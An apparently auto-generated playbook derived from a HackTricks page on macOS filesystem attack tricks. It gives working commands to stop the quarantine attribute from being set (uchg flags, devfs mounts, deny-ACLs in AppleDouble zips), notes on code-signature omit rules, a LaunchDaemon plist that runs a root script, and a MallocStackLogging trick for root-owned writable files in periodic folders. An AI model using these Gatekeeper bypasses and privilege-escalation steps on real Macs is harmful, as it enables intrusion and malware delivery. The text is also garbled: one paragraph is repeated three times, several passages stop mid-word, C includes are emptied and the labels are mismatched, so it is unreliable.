# macOS FS Tricks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-70260EF074AB8C00`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-fs-tricks/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-fs-tricks/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Permissions in a directory: read - you can enumerate the directory entries write - you can delete/write files in the directory and you can delete empty folders. But you cannot delete/modify non-empty folders unless you have write permissions over it. You cannot modify the name of a folder unless you own it. execute - you are allowed to traverse the directory - if you don’t have this right, you can’t access any files inside it, or in any subdirectories.

## Concept

Permissions in a directory: read - you can enumerate the directory entries write - you can delete/write files in the directory and you can delete empty folders. But you cannot delete/modify non-empty folders unless you have write permissions over it. You cannot modify the name of a folder unless you own it. execute - you are allowed to traverse the directory - if you don’t have this right, you can’t access any files inside it, or in any subdirectories.

## Objective

Permissions in a directory: read - you can enumerate the directory entries write - you can delete/write files in the directory and you can delete empty folders. But you cannot delete/modify non-empty folders unless you have write permissions over it. You cannot modify the name of a folder unless you own it. execute - you are allowed to traverse the directory - if you don’t have this right, you can’t access any files inside it, or in any subdirectories.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- .fileloc
- uchg / uchange / uimmutable flag
- defvfs mount
- writeextattr ACL

## Tools

file, openssl

## Phases

### analysis: .fileloc

Files with .fileloc extension can point to other applications or binaries so when they are open, the application/binary will be the one executed.\ Example:

Documented artifact:

    URL
    file:///System/Applications/Calculator.app
    URLPrefix
    0

### flag_recovery: uchg / uchange / uimmutable flag

If a file/folder has this immutable attribute it won't be possible to put an xattr on it

```bash
echo asd > /tmp/asd
chflags uchg /tmp/asd # "chflags uchange /tmp/asd" or "chflags uimmutable /tmp/asd"
xattr -w com.apple.quarantine "" /tmp/asd
xattr: [Errno 1] Operation not permitted: '/tmp/asd'

ls -lO /tmp/asd
# check the "uchg" in the output
```

### analysis: defvfs mount

A devfs mount doesn't support xattr, more info in CVE-2023-32364

```bash
mkdir /tmp/mnt
mount_devfs -o noowners none "/tmp/mnt"
chmod 777 /tmp/mnt
mkdir /tmp/mnt/lol
xattr -w com.apple.quarantine "" /tmp/mnt/lol
xattr: [Errno 1] Operation not permitted: '/tmp/mnt/lol'
```

### analysis: writeextattr ACL

This ACL prevents from adding xattrs to the file

```bash
rm -rf /tmp/test*
echo test >/tmp/test
chmod +a "everyone deny write,writeattr,writeextattr,writesecurity,chown" /tmp/test
ls -le /tmp/test
ditto -c -k test test.zip
# Download the zip from the browser and decompress it, the file should be without a quarantine xattr

cd /tmp
echo y | rm test

# Decompress it with ditto
ditto -x -k --rsrc test.zip .
ls -le /tmp/test

# Decompress it with open (if sandboxed decompressed files go to the Downloads folder)
open test.zip
sleep 1
ls -le /tmp/test
```

### analysis: **com.apple.acl.text xattr + AppleDouble**

AppleDouble file format copies a file including its ACEs. In the source code it's possible to see that the ACL text representation stored inside the xattr called com.apple.acl.text is going to be set as ACL in the decompressed file. So, if you compressed an application into a zip file with AppleDouble file format with an ACL that prevents other xattrs to be written to it... the quarantine xattr wasn't set into de application: Check the original report for more information. To replicate this we f

```bash
# Everything will be happening here
mkdir /tmp/temp_xattrs
cd /tmp/temp_xattrs

# Create a folder and a file with the acls and xattr
mkdir del
mkdir del/test_fold
echo test > del/test_fold/test_file
chmod +a "everyone deny write,writeattr,writeextattr,writesecurity,chown" del/test_fold
chmod +a "everyone deny write,writeattr,writeextattr,writesecurity,chown" del/test_fold/test_file
ditto -c -k del test.zip

# uncomporess to get it back
ditto -x -k --rsrc test.zip .
ls -le test
```

### exploitation: Bypass Code Signatures

Bundles contains the file _CodeSignature/CodeResources which contains the hash of every single file in the bundle. Note that the hash of CodeResources is also embedded in the executable, so we can't mess with that, either. However, there are some files whose signature won't be checked, these have the key omit in the plist, like: It's possible to calculate the signature of a resource from the cli with: {% code overflow="wrap" %}

Documented artifact:

...
	rules
	
...
		^Resources/.*\.lproj/locversion.plist$
		
			omit
			
			weight
			1100
		
...
	
	rules2
...
		^(.*/)?\.DS_Store$
		
			omit
			
			weight
			2000
		
...
		^PkgInfo$
		
			omit
			
			weight
			20
		
...
		^Resources/.*\.lproj/locversion.plist$
		
			omit
			
			weight
			1100
		
...

### exploitation: Bypass Code Signatures (command 2)

Bundles contains the file _CodeSignature/CodeResources which contains the hash of every single file in the bundle. Note that the hash of CodeResources is also embedded in the executable, so we can't mess with that, either. However, there are some files whose signature won't be checked, these have the key omit in the plist, like: It's possible to calculate the signature of a resource from the cli with: {% code overflow="wrap" %}

```bash
openssl dgst -binary -sha1 /System/Cryptexes/App/System/Applications/Safari.app/Contents/Resources/AppIcon.icns | openssl base64
```

### analysis: Mount dmgs

A user can mount a custom dmg created even on top of some existing folders. This is how you could create a custom dmg package with custom content: {% code overflow="wrap" %} Usually macOS mounts disk talking to the com.apple.DiskArbitrarion.diskarbitrariond Mach service (provided by /usr/libexec/diskarbitrationd). If adding the param -d to the LaunchDaemons plist file and restarted, it will store logs it will store logs in /var/log/diskarbitrationd.log.\ However, it's possible to use tools like

```bash
# Create the volume
hdiutil create /private/tmp/tmp.dmg -size 2m -ov -volname CustomVolName -fs APFS 1>/dev/null
mkdir /private/tmp/mnt

# Mount it
hdiutil attach -mountpoint /private/tmp/mnt /private/tmp/tmp.dmg 1>/dev/null

# Add custom content to the volume
mkdir /private/tmp/mnt/custom_folder
echo "hello" > /private/tmp/mnt/custom_folder/custom_file

# Detach it
hdiutil detach /private/tmp/mnt 1>/dev/null

# Next time you mount it, it will have the custom content you wrote

# You can also create a dmg from an app using:
hdiutil create -srcfolder justsome.app justsome.dmg
```

### analysis: Daemons

Write an arbitrary LaunchDaemon like /Library/LaunchDaemons/xyz.hacktricks.privesc.plist with a plist executing an arbitrary script like: Just generate the script /Applications/Scripts/privesc.sh with the commands you would like to run as root.

Documented artifact:

    
        Label
        com.sample.Load
        ProgramArguments
        
            /Applications/Scripts/privesc.sh
        
        RunAtLoad

### analysis: Generate writable files as other users

This will generate a file that belongs to root that is writable by me (code from here). This might also work as privesc:

```bash
DIRNAME=/usr/local/etc/periodic/daily

mkdir -p "$DIRNAME"
chmod +a "$(whoami) allow read,write,append,execute,readattr,writeattr,readextattr,writeextattr,chown,delete,writesecurity,readsecurity,list,search,add_file,add_subdirectory,delete_child,file_inherit,directory_inherit," "$DIRNAME"

MallocStackLogging=1 MallocStackLoggingDirectory=$DIRNAME MallocStackLoggingDontDeleteStackLogFile=1 top invalidparametername

FILENAME=$(ls "$DIRNAME")
echo $FILENAME
```

### analysis: POSIX Shared Memory

POSIX shared memory allows processes in POSIX-compliant operating systems to access a common memory area, facilitating faster communication compared to other inter-process communication methods. It involves creating or opening a shared memory object with shm_open(), setting its size with ftruncate(), and mapping it into the process's address space using mmap(). Processes can then directly read from and write to this memory area. To manage concurrent access and prevent data corruption, synchroniz

```c
// gcc producer.c -o producer -lrt
#include 
#include 
#include 
#include 
#include 
#include 

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Create the shared memory object
    int shm_fd = shm_open(name, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Configure the size of the shared memory object
    if (ftruncate(shm_fd, SIZE) == -1) {
        perror("ftruncate");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Write to the shared memory
    sprintf(ptr, "Hello from Producer!");

    // Unmap and close, but do not unlink
    munmap(ptr, SIZE);
    close(shm_fd);

    return 0;
}
```

### analysis: POSIX Shared Memory (command 2)

POSIX shared memory allows processes in POSIX-compliant operating systems to access a common memory area, facilitating faster communication compared to other inter-process communication methods. It involves creating or opening a shared memory object with shm_open(), setting its size with ftruncate(), and mapping it into the process's address space using mmap(). Processes can then directly read from and write to this memory area. To manage concurrent access and prevent data corruption, synchroniz

```c
// gcc consumer.c -o consumer -lrt
#include 
#include 
#include 
#include 
#include 
#include 

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Open the shared memory object
    int shm_fd = shm_open(name, O_RDONLY, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Read from the shared memory
    printf("Consumer received: %s\n", (char *)ptr);

    // Cleanup
    munmap(ptr, SIZE);
    close(shm_fd);
    shm_unlink(name); // Optionally unlink

    return 0;
}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-fs-tricks/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-fs-tricks/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
